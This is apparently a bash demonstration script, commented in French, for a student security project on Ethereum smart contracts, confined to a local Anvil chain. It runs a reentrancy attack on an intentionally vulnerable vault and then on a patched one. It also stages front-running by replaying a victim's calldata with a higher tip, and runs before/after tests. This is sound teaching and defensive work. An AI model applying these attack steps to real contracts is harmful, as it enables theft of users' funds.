#!/usr/bin/env bash
# Demonstration de soutenance EtherShield, sur Anvil uniquement.
#   ./script/demo.sh            avec pauses (Entree pour avancer)
#   ./script/demo.sh --auto     sans pause (repetition)
# Prerequis : `anvil` lance dans un autre terminal.
set -euo pipefail
cd "$(dirname "$0")/.."
RPC=http://127.0.0.1:8545
AUTO=${1:-}

pause() { [ "$AUTO" = "--auto" ] || read -rp $'\n[Entree pour continuer] '; }
title() { printf '\n\033[1;36m=== %s ===\033[0m\n' "$*"; }
bal()   { cast balance --ether "$1" --rpc-url $RPC; }

[ "$(cast chain-id --rpc-url $RPC 2>/dev/null || true)" = "31337" ] || {
  echo "Anvil introuvable sur $RPC (chaine 31337). Lancez 'anvil' dans un autre terminal."; exit 1; }

# Comptes fictifs fournis et deverrouilles par Anvil : aucune cle privee dans ce script.
ACC=()
while IFS= read -r a; do ACC+=("$a"); done < <(cast rpc eth_accounts --rpc-url $RPC | grep -oE '0x[0-9a-fA-F]{40}')
DEPLOYER=${ACC[0]}; ALICE=${ACC[1]}; MALLORY=${ACC[2]}

send() { # send <from> <args de cast send...>
  local from=$1; shift
  cast send --rpc-url $RPC --unlocked --from "$from" "$@"
}
create() { # create <chemin:Contrat> [options...]
  local c=$1; shift
  forge create "$c" --rpc-url $RPC --unlocked --from "$DEPLOYER" --broadcast "$@" | awk '/Deployed to/ {print $3}'
}

vault_scenario() { # vault_scenario <chemin:Contrat>
  local vault actor
  vault=$(create "$1")
  actor=$(create test/helpers/LabActors.sol:ReentrantDepositor --constructor-args "$vault")
  send "$ALICE" "$vault" "deposit()" --value 10ether >/dev/null
  echo "Vault        : $vault"
  echo "Avant        : vault = $(bal "$vault") ETH (depot d'Alice), attaquant = $(bal "$actor") ETH"
  # gas-limit explicite : la transaction est minee meme si elle echoue
  if send "$MALLORY" "$actor" "run()" --value 1ether --gas-limit 2000000 >/dev/null 2>&1 \
     && [ "$(bal "$actor")" != "0.000000000000000000" ]; then
    printf '\033[1;31mAttaque REUSSIE\033[0m\n'
  else
    printf '\033[1;32mAttaque BLOQUEE (transaction annulee)\033[0m\n'
  fi
  echo "Apres        : vault = $(bal "$vault") ETH, attaquant = $(bal "$actor") ETH"
}

title "1/5  ES-01 : attaque du vault vulnerable sur Anvil"
vault_scenario src/vulnerable/Reentrancy.sol:VulnerableVault
pause

title "2/5  La correction : Checks-Effects-Interactions + ReentrancyGuard"
diff --color=always -u src/vulnerable/Reentrancy.sol src/secure/SecureVault.sol | tail -n +4 || true
pause

title "3/5  Meme attaque sur le vault corrige"
vault_scenario src/secure/SecureVault.sol:SecureVault
pause

title "4/5  ES-05 : front-running dans le mempool d'Anvil"
restore() { cast rpc evm_setAutomine true --rpc-url $RPC >/dev/null 2>&1 || true; }
trap restore EXIT
BOUNTY=$(create src/vulnerable/FrontRunning.sol:VulnerableBounty --value 5ether --constructor-args "$(cast keccak satoshi)")
cast rpc evm_setAutomine false --rpc-url $RPC >/dev/null
TX_A=$(send "$ALICE" "$BOUNTY" "solve(string)" satoshi --gas-limit 200000 --gas-price 20gwei --priority-gas-price 1gwei --async)
echo "Alice diffuse sa solution          (pourboire  1 gwei) : $TX_A"
INPUT=$(cast tx "$TX_A" input --rpc-url $RPC)
echo "Mallory lit le mempool, calldata   : ${INPUT:0:42}..."
TX_M=$(send "$MALLORY" "$BOUNTY" "$INPUT" --gas-limit 200000 --gas-price 60gwei --priority-gas-price 40gwei --async)
echo "Mallory rejoue le meme calldata    (pourboire 40 gwei) : $TX_M"
cast rpc evm_mine --rpc-url $RPC >/dev/null
restore
echo "Position dans le bloc              : Mallory = $(cast receipt "$TX_M" transactionIndex --rpc-url $RPC), Alice = $(cast receipt "$TX_A" transactionIndex --rpc-url $RPC)"
echo "Transaction reussie ?              : Mallory = $(cast receipt "$TX_M" status --rpc-url $RPC), Alice = $(cast receipt "$TX_A" status --rpc-url $RPC)"
WINNER=$(cast call "$BOUNTY" "winner()(address)" --rpc-url $RPC)
echo "Gagnant enregistre                 : $WINNER"
if [ "$WINNER" = "$(cast to-check-sum-address "$MALLORY")" ]; then echo "=> Mallory, alors qu'Alice a trouve et diffuse la reponse en premier."; fi
pause

title "5/5  Preuves automatisees : avant puis apres correction"
echo "--- AVANT : proprietes de securite sur les contrats vulnerables (6 echecs attendus)"
FOUNDRY_PROFILE=before forge test 2>&1 | grep -E '^(\[|Suite)' | awk '!seen[$0]++' || true
pause
echo "--- APRES : non-regression, fuzzing et invariants sur les contrats corriges"
forge test --no-match-path 'test/exploits/*' 2>&1 | grep -E '^(\[PASS|\[FAIL|Ran .* tests passed|Ran [0-9]+ test suites)' || true
